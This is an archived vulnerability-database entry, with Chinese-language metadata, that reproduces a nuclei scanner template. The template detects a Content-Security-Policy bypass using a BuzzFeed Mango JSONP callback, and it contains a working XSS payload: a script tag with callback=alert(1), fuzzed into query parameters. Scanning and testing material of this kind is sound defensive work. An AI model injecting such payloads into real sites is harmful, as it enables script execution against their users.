---
title: 'buzzfeed-mango-csp-bypass: Content-Security-Policy Bypass - BuzzFeed Mango'
cve: ''
severity: 中危
type: ''
vendor: ''
product: buzzfeed mango
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/buzzfeed-mango-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/q_WdQE9PF9byYCEmTvUz1Q72seUDf32rf7z1WyhoLuuat-yMYRqGvDk687iQ_pxmJm57eLfi14hF0jdm7YUNcPRVqLcZnpNr3dQ6Jdzy40q40romJTBa6D0SsA
references:
- https://s4e.io/tools/buzzfeed-mango-content-security-policy-bypass-scanner
- https://github.com/Ruulian/CSPass/blob/master/cspass.py
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://www.crac-learning.com/post/content-security-policy-csp-bypass
- https://www.clear-gate.com/blog/bypassing-content-security-policy-csp/
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://www.verylazytech.com/pentesting-web/content-security-policy-csp-bypass
- https://github.com/b4rdia/HackTricks/blob/master/pentesting-web/content-security-policy-csp-bypass/csp-bypass-self-+-unsafe-inline-with-iframes.md
---

# buzzfeed-mango-csp-bypass: Content-Security-Policy Bypass - BuzzFeed Mango

> 数据来源：[BiuPoC](https://poc.biu.life/ti/q_WdQE9PF9byYCEmTvUz1Q72seUDf32rf7z1WyhoLuuat-yMYRqGvDk687iQ_pxmJm57eLfi14hF0jdm7YUNcPRVqLcZnpNr3dQ6Jdzy40q40romJTBa6D0SsA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：buzzfeed mango
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: buzzfeed-mango-csp-bypass

info:
  name: Content-Security-Policy Bypass - BuzzFeed Mango
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,buzzfeed-mango,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "buzzfeed.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: buzzfeed_mango_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://mango.buzzfeed.com/polls/service/editorial/post?poll_id=121996521&result_id=1&callback=alert(1)%2f%2f"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "buzzfeed_mango_csp_xss == true"
# digest: 490a0046304402206c6146a703ee90e004ed70703bdbe4eeb37e53de94740ca250ada14ad22ef8ce02205051847d43eb1327c33e3d6921670bcc023bc809295b444db7dab34ddfb9b45a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_buzzfeed-mango-csp-bypass-content-security-policy-bypass-buzzfeed-mango.yaml`](../../pocs/2025/2025_buzzfeed-mango-csp-bypass-content-security-policy-bypass-buzzfeed-mango.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/buzzfeed-mango-csp-bypass.yaml
- https://s4e.io/tools/buzzfeed-mango-content-security-policy-bypass-scanner
- https://github.com/Ruulian/CSPass/blob/master/cspass.py
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://www.crac-learning.com/post/content-security-policy-csp-bypass
- https://www.clear-gate.com/blog/bypassing-content-security-policy-csp/
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://www.verylazytech.com/pentesting-web/content-security-policy-csp-bypass
- https://github.com/b4rdia/HackTricks/blob/master/pentesting-web/content-security-policy-csp-bypass/csp-bypass-self-+-unsafe-inline-with-iframes.md
